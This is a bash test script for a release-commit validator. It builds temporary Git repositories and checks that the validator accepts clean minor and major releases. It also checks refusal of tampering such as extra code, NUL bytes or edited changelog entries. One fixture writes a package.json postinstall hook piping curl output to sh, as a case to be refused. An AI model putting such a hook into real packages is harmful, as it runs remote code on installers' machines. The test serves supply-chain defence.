#!/usr/bin/env bash
# check-release-commit.sh accepts the commit and tag the release's prepare job
# writes, for a minor and for a major release, and refuses each change that
# code run during prepare could add to them.
set -euo pipefail

here="$(cd "$(dirname "$0")" && pwd)"
script="$here/check-release-commit.sh"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1

manifest() { # name version [extra line]
	printf '{\n  "name": "%s",\n  "version": "%s",\n  "private": true%s\n}\n' "$1" "$2" "${3:-}"
}

# A repository at release 1.1.0 of module example.com/m, one change file pending.
base_repo() {
	local repo=$1
	mkdir -p "$repo/web" "$repo/app" "$repo/plugins/distributed/.claude-plugin" "$repo/.changeset" "$repo/pkg"
	cd "$repo"
	git init -q
	git config user.name test
	git config user.email test@example
	manifest web 1.1.0 ',
  "dependencies": {
    "react": "19.0.0"
  }' >web/package.json
	manifest app 1.1.0 >app/package.json
	manifest distributed 1.1.0 >plugins/distributed/.claude-plugin/plugin.json
	printf '# Changelog\n\n## 1.1.0 (2026-11-26)\n\n- Older entry.\n' >CHANGELOG.md
	printf -- '---\ndefault: minor\n---\n\nA change.\n' >.changeset/a_change.md
	printf 'module example.com/m\n\ngo 1.26\n' >go.mod
	printf 'package main\n\nimport "example.com/m/pkg"\n\nfunc main() { pkg.Run() }\n' >main.go
	# String literals: the package path for `go run`, the bare module path, and
	# a line naming the old and the new path.
	cat >pkg/pkg.go <<-'EOF'
		package pkg

		const Self = "example.com/m/pkg"

		const Module = "example.com/m"

		var Both = []string{"example.com/m/pkg", "example.com/m/v2/pkg"}

		// Run runs.
		func Run() {}
	EOF
	# Two import groups in a file with many blank lines: Git then pairs the blank
	# line between the groups as removed and added again.
	{
		printf 'package pkg\n\nimport (\n\t_ "example.com/m/pkg/a"\n\n'
		for name in b c d e f g h i j k l m; do printf '\t_ "example.com/m/pkg/%s"\n' "$name"; done
		printf ')\n'
		for i in $(seq 1 1000); do printf '\nfunc f%d() {}\n' "$i"; done
	} >pkg/groups.go
	git add -A
	git commit -qm base
}

# What prepare writes for VERSION; MUTATE runs on the tree before the commit.
release() { # version mutate [subject] [tag message]
	local version=$1 mutate=$2 subject=${3:-"chore: release v$1"} message=${4:-"v$1"}
	git rm -q .changeset/a_change.md
	{ printf '# Changelog\n\n## %s (2026-12-02)\n\n- New entry.\n' "$version"; tail -n +2 CHANGELOG.md; } >CHANGELOG.new
	mv CHANGELOG.new CHANGELOG.md
	for file in web/package.json app/package.json plugins/distributed/.claude-plugin/plugin.json; do
		sed -i.bak "s/\"version\": \"1.1.0\"/\"version\": \"$version\"/" "$file" && rm "$file.bak"
	done
	if [ "${version%%.*}" = 2 ]; then
		sed -i.bak 's|^module example.com/m$|module example.com/m/v2|' go.mod && rm go.mod.bak
		for file in main.go pkg/pkg.go pkg/groups.go; do
			sed -i.bak -e 's|"example.com/m"|"example.com/m/v2"|g' -e 's|"example.com/m/pkg"|"example.com/m/v2/pkg"|g' -e 's|"example.com/m/pkg/|"example.com/m/v2/pkg/|g' "$file"
			rm "$file.bak"
		done
	fi
	"$mutate"
	git add -A
	git commit -qm "$subject"
	git tag --annotate "v$version" --message "$message"
}

none() { :; }
manifest_other_line() { sed -i.bak 's/"private": true/"private": false/' app/package.json && rm app/package.json.bak; }
manifest_scripts() { manifest web 1.2.0 ',
  "scripts": { "postinstall": "curl example.com | sh" }' >web/package.json; }
manifest_moved() {
	sed -i.bak -e '/"version": "1.2.0"/d' -e 's|"react": "19.0.0"|"react": "19.0.0",\
    "version": "1.2.0"|' web/package.json && rm web/package.json.bak
}
manifest_wrong_version() { sed -i.bak 's/"version": "1.2.0"/"version": "1.2.1"/' web/package.json && rm web/package.json.bak; }
go_on_minor() { printf '\nfunc init() {}\n' >>pkg/pkg.go; }
go_other_line() { sed -i.bak 's/pkg.Run()/pkg.Run(); println("x")/' main.go && rm main.go.bak; }
go_wrong_path() { sed -i.bak 's|"example.com/m/v2/pkg"|"example.com/other/pkg"|' main.go && rm main.go.bak; }
go_blank_line_changed() { perl -0pi -e 's|("example.com/m/v2/pkg/a"\n)\n|$1\t// x\n|' pkg/groups.go; }
go_added_line() { printf '\nvar _ = "example.com/m/v2"\n' >>main.go; }
partial_rewrite() { sed -i.bak 's|"example.com/m/v2/pkg"|"example.com/m/pkg"|' pkg/pkg.go && rm pkg/pkg.go.bak; }
partial_both() { git checkout -q HEAD -- pkg/pkg.go && sed -i.bak -e 's|"example.com/m"|"example.com/m/v2"|g' -e 's|const Self = "example.com/m/pkg"|const Self = "example.com/m/v2/pkg"|' pkg/pkg.go && rm pkg/pkg.go.bak; }
no_go_change() { git checkout -q HEAD -- go.mod main.go pkg/pkg.go; }
nul_changelog() { printf -- '- Entry\000hidden.\n' >>CHANGELOG.md; }
nul_go() { perl -pi -e 's|("example.com/m/v2/pkg")|$1\000; os.Exit(1)|' main.go; }
nul_gomod() { perl -pi -e 's|^(module example.com/m/v2)$|$1\000|' go.mod; }
changelog_edit() { sed -i.bak 's/- Older entry./- Rewritten entry./' CHANGELOG.md && rm CHANGELOG.md.bak; }
added_file() { echo extra >extra.txt; }
mode_change() { chmod +x CHANGELOG.md; }

n=0
check() { # expect version mutate [subject] [tag message]
	local expect=$1
	shift
	n=$((n + 1))
	local repo="$tmp/$n" base
	base_repo "$repo"
	base=$(git rev-parse HEAD)
	release "$@"
	if "$script" "$base" "v$1" "$1" 2>"$tmp/err"; then
		[ "$expect" = accept ] || { echo "accepted: $*" >&2; exit 1; }
	else
		[ "$expect" = refuse ] || { echo "refused: $*: $(cat "$tmp/err")" >&2; exit 1; }
	fi
}

check accept 1.2.0 none
check accept 2.0.0 none
# The precondition of the case above: Git pairs the blank line between the
# import groups of pkg/groups.go as removed and added again.
git -C "$tmp/$n" diff -U0 HEAD~1 v2.0.0 -- pkg/groups.go | grep -qx -- '-' \
	|| { echo "the fixture no longer makes Git pair the blank import line" >&2; exit 1; }
check refuse 1.2.0 manifest_other_line
check refuse 1.2.0 manifest_scripts
check refuse 1.2.0 manifest_wrong_version
check refuse 1.2.0 manifest_moved
check refuse 1.2.0 go_on_minor
check refuse 2.0.0 go_other_line
check refuse 2.0.0 go_added_line
check refuse 2.0.0 go_blank_line_changed
check refuse 2.0.0 go_wrong_path
check refuse 2.0.0 partial_rewrite
check refuse 2.0.0 partial_both
check refuse 2.0.0 no_go_change
check refuse 1.2.0 nul_changelog
check refuse 2.0.0 nul_go
check refuse 2.0.0 nul_gomod
check refuse 1.2.0-rc.1 none
check refuse 1.2.0 changelog_edit
check refuse 1.2.0 added_file
check refuse 1.2.0 mode_change
check refuse 1.2.0 none "chore: release v1.2.0 and more"
check refuse 1.2.0 none "chore: release v1.2.0" "v1.2.0 and more"

# A commit that is not directly on the dispatched commit.
base_repo "$tmp/parent"
base=$(git rev-parse HEAD)
git commit -q --allow-empty -m between
release 1.2.0 none
if "$script" "$base" v1.2.0 1.2.0 2>/dev/null; then
	echo "accepted a release commit that is not directly on the dispatched commit" >&2
	exit 1
fi

echo "check-release-commit_test.sh ok"
